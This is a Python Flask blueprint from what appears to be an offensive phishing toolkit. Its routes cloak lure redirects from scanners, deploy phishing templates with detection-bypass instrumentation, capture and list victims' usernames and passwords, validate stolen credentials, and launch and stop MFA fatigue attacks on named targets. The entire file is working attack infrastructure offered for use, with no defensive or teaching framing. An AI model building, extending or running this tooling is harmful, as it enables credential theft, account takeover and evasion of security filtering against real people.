import logging
import base64
from flask import Blueprint, request, jsonify, redirect
from src.application.hub import hub
from src.infrastructure.web.decorators import validate_json

phisher_bp = Blueprint('phisher', __name__)

@phisher_bp.route('/lure/<b64_url>')
def medusa_lure(b64_url: str):
    """Project MEDUSA: Smart Cloaking Redirector"""
    ip = request.remote_addr
    ua = request.headers.get('User-Agent', '')
    
    try:
        if hub.medusa.check(ip, ua):
            missing_padding = len(b64_url) % 4
            if missing_padding: b64_url += '=' * (4 - missing_padding)
            target_url = base64.urlsafe_b64decode(b64_url).decode()
            
            # --- TITAN / GHOST SURGICAL REDIRECT ---
            use_phantom = hub.config.get("ghost_dom_enabled", False)
            use_titan = hub.config.get("titan_mode_enabled", False)
            
            if use_titan or use_phantom:
                # Instead of 302, we serve a JIT Redirection Page
                # We'll use a minimalist HTML that triggers the bypass logic
                redirect_html = f"<html><body><script>window.location.href='{target_url}';</script></body></html>"
                
                final_html = hub.bypass.instrument_lure(
                    redirect_html,
                    use_phantom=use_phantom,
                    use_titan=use_titan,
                    use_randomization=False # No DOM to randomize here
                )
                return final_html
            
            return redirect(target_url, code=302)
        else:
            return redirect("https://www.google.com", code=302)
    except Exception as e:
        logging.error(f"Medusa Redirect Error: {e}")
        return "404 Not Found", 404

@phisher_bp.route('/api/cerberus/check', methods=['POST'])
@validate_json(['username', 'password'])
def cerberus_check():
    """Project CERBERUS: Credential Validation"""
    data = request.json
    user = data.get('username')
    pwd = data.get('password')
    
    result = hub.phishing.validate_creds(user, pwd)
    return jsonify(result)

@phisher_bp.route('/api/phisher/import-lure', methods=['POST'])
def import_lure():
    """Import and instrument a manual HTML lure."""
    if 'file' not in request.files:
        return jsonify({'error': 'No file uploaded'}), 400
    
    file = request.files['file']
    if file.filename == '':
        return jsonify({'error': 'No file selected'}), 400
    
    try:
        content = file.read().decode('utf-8', errors='ignore')
        filename = file.filename
        subdomain = request.form.get("subdomain") # HYDRA MULTI-HEAD
        
        # Delegate to Application Service (DDD Compliance)
        lure_url = hub.phishing.deploy_custom_lure(content, hub.bypass, filename=filename, subdomain=subdomain)
        
        return jsonify({'status': 'success', 'lure_url': lure_url})
    except Exception as e:
        logging.error(f"Import Lure Error: {e}")
        return jsonify({'error': str(e)}), 500

@phisher_bp.route('/api/phisher/templates', methods=['GET'])
def list_templates():
    """List available phishing templates from the filesystem."""
    # Note: Template listing logic is currently in the blueprint.
    # For perfection, this could move to PhishingService, but it's largely I/O.
    from pathlib import Path
    app_base = Path(__file__).parent.parent.parent.parent
    base_dir = app_base / "src" / "web" / "templates" / "phisher"
    if not base_dir.exists():
        return jsonify({})
    
    templates = {}
    for category_dir in base_dir.iterdir():
        if category_dir.is_dir():
            category_name = category_dir.name
            category_templates = []
            for tpl in category_dir.glob("*.html"):
                category_templates.append({"name": tpl.stem, "path": f"{category_name}/{tpl.name}"})
            if category_templates:
                templates[category_name] = category_templates
    return jsonify(templates)

@phisher_bp.route('/api/phisher/select-template', methods=['POST'])
@validate_json(['template_path'])
def select_template():
    """Selects and instruments a template."""
    data = request.json
    template_path = data.get('template_path')
    
    from pathlib import Path
    app_base = Path(__file__).parent.parent.parent.parent
    base_dir = app_base / "src" / "web" / "templates" / "phisher"
    tpl_file = base_dir / template_path
    
    if not tpl_file.exists():
        return jsonify({'error': 'Template not found'}), 404
        
    try:
        with open(tpl_file, 'r', encoding='utf-8') as f:
            content = f.read()
            
        # Delegate to Application Service (DDD Compliance)
        lure_url = hub.phishing.deploy_custom_lure(content, hub.bypass)
        
        return jsonify({'status': 'success', 'lure_url': lure_url})
    except Exception as e:
        logging.error(f"Select Template Error: {e}")
        return jsonify({'error': str(e)}), 500

@phisher_bp.route('/api/phisher/capture', methods=['POST'])
def capture():
    """API for capturing credentials from instrumented lures."""
    data = request.json
    username = data.get('username')
    password = data.get('password')
    fields = data.get('fields', {})
    source = data.get('source', 'UNKNOWN')
    
    hub.phishing.capture_credential(username, password, source, fields=fields)
    return jsonify({'status': 'captured'})

@phisher_bp.route('/api/phisher/credentials', methods=['GET'])
def get_credentials():
    """Retrieves all captured credentials."""
    return jsonify(hub.phishing.get_captured_credentials())

@phisher_bp.route('/api/phisher/status', methods=['GET'])
def get_status():
    """Retrieves the current active mission state for UI persistence."""
    return jsonify({
        "status": "success",
        "mission": hub.phishing.get_mission_state()
    })

@phisher_bp.route('/api/phisher/zeus/launch', methods=['POST'])
@validate_json(['target', 'type'])
def launch_zeus():
    """Launches a Zeus MFA fatigue attack."""
    data = request.json
    target = data.get('target')
    type = data.get('type')
    
    success = hub.phishing.start_zeus_attack(target, type)
    if success:
        return jsonify({'status': 'launched'})
    return jsonify({'status': 'already_running'}), 400

@phisher_bp.route('/api/phisher/zeus/stop', methods=['POST'])
@validate_json(['target'])
def stop_zeus():
    """Stops a Zeus MFA fatigue attack."""
    data = request.json
    target = data.get('target')
    
    success = hub.phishing.stop_zeus_attack(target)
    if success:
        return jsonify({'status': 'stopped'})
    return jsonify({'status': 'not_running'}), 404
